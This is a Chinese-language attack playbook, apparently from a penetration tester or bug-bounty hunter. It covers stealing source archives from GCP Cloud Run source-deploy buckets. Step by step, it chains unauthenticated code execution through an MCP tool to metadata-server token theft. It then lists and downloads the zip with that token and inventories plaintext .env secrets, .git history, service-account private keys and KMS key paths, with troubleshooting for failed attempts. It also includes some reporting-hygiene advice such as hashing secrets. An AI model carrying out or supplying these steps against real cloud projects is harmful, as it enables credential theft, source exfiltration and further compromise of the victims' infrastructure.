# GCP Cloud Run 源码归档桶访问控制失效：运行时 compute SA 可列举并下载完整源码 zip（含明文 env、完整 .git、SA 私钥）

## 适用条件
- 目标服务用 **Cloud Run「从源码部署」**（`gcloud run deploy --source`），GCP 会把源码打包上传到自动创建的桶 `run-sources-<project>-<region>`。**用镜像部署不会有这个桶。**
- 已有一个**能在该容器内执行代码**的面（本例是零凭据可达的 MCP 工具：`initialize` 无条件签发 session，`tools/call` 的表达式参数进 `new Function` → `child_process.spawnSync`）。不需要任何 GCP 凭据。
- 容器能访问 GCE metadata（Cloud Run 默认提供）。

## 1) 容器内取 compute SA token
child 内执行（node/python 均可）：
```
GET http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
Metadata-Flavor: Google
```
→ `{"access_token":"<1024B>","expires_in":1799,"token_type":"Bearer"}`，SA 形如 `<project-number>-compute@developer.gserviceaccount.com`。
**token 只有 ~30 分钟，拿到即用**；跨请求搬运时用 gzip+base64 走目标自己的写面回读，或干脆在同一个 child 里跑完下面所有 GCS 请求（最稳）。

## 2) 列举：先按服务前缀扫，再列全
```
GET https://storage.googleapis.com/storage/v1/b/run-sources-<project>-<region>/o?prefix=services/<svc>/&maxResults=50
Authorization: Bearer <SA token>
```
判读：
- `200` + `{"items":[...]}` ⇒ `storage.objects.list` 对该 SA 开放。
- `200` + `{"items":[]}`（body 仅 3 字节）⇒ 该服务**不在这个桶**里；源码部署按服务分目录，不同服务可能各自一个桶。
- `403` + `storage.objects.list denied` ⇒ 收手（或 token 无效/过期）。

对象名形如 `services/<svc>/<unix-ts>.<buildid>-<hash>.zip`，取 `size` 与 `updated` 最新的那个。

## 3) 下载（两条路径都要试）
```
GET https://storage.googleapis.com/storage/v1/b/<BUCKET>/o/services%2F<svc>%2F<obj>.zip?alt=media
Authorization: Bearer <SA token>
```
- 整包：`200` + `Content-Length: <size>`。
- 只读尾部（快速判 zip 真假，省流量）：
```
Range: bytes=-2097152
```
→ `206` + `Content-Range: bytes <start>-<end>/<total>`，能读到 EOCD 与中央目录。

## 4) 权限颗粒判读（决定是「桶全开」还是「对象级放行」）
必须跑三条对照，否则定级会错：
| 对照 | 期望 | 含义 |
|---|---|---|
| `GET /storage/v1/b/<BUCKET>`（bucket.get，**不带** `/o`） | `403` | 权限颗粒在 `storage.objects.*`，不是整个桶 |
| 同一 token 打**生产**项目的同名桶 `run-sources-<prod>-<region>/o` | `403` | 只有该项目/环境的桶开着 |
| **不带** `Authorization` 打同一 `/o` | `403` `storage.objects.list denied` | 不是公共桶，200 与身份强相关 |

## 5) 解包取证清单（先算哈希，别把明文贴进报告）
中央目录条目数 → 解压总量 → 顶层分布（`.git` / `dist` / `src` / `.husky` / `tests`）。重点看：
- `.env` / `.staging.env`：**只记录键名 + `len` + `sha8`**，不落明文。常见命中：主/测试库 DSN、Redis 口令、监控口令、第三方支付/行情 API key、`*_PUBLIC_KEY`、`<SERVICE>_PK`（66 字符即 EVM 私钥）。
- `*.service-account.json`：`type=service_account`、`private_key` PEM 长度（1732B = 完整 RSA 2048）、`client_email` 尾缀。
- `.git/`：`HEAD=ref: refs/heads/<branch>`、`config` 里的 remote、`packed-refs` 体积 ⇒ **完整提交史可反查已删除的配置/凭据**。
- `src/**/kms.ts` / `constants`：`projects/<p>/locations/<r>/keyRings/<kr>/cryptoKeys/<name>` 清单 ⇒ 可映射密钥用途（fee-verifier / gasless-executor / relayer…）。

## 6) 常见失败原因（都是假阴性来源）
- `403`：token 过期（1799s）、SA 不是运行时 SA、或路径写成 `bucket.get`（漏了 `/o`）。
- `404`：桶名猜错。格式是 `run-sources-<project>-<region>`，**region 与 project 都要精确**；有的组织用自定义桶名。
- `200` 但 items 为空：`prefix` 写错，或该服务不是源码部署（镜像部署不产生归档）。
- 列举 200 但下载 403：只给了 `objects.list` 没给 `objects.get`；改走 `?alt=media` + `Range` 再试。
- 走平台代理拿 000/TLS EOF：容器内直连 `storage.googleapis.com`，不要继承 HTTP(S)_PROXY。

## 7) 危害边界（如实）
- 一次可拿全：业务全量源码（含签名/KMS 调用逻辑）、完整提交史、两份明文 env、GCP SA 私钥 JSON。
- 但**不是每种密钥都在 .env 里**：有的签名私钥只在运行时环境变量（本例 `API_SIGNATURE_PRIVATE_KEY` / `MESSAGE_SIGN_PRIVATE_KEY` 在 `.env` 与 `.staging.env` 双份中零命中）⇒ 不要据此声称「签名面已打通」。
- 私钥类要**离线派生地址/指纹**再与已知地址比对，未比对前不宣称链上权能。
- 与「私有镜像层里的 .env」是**两个独立存储面**，可分别成立、分别计数，不算重复。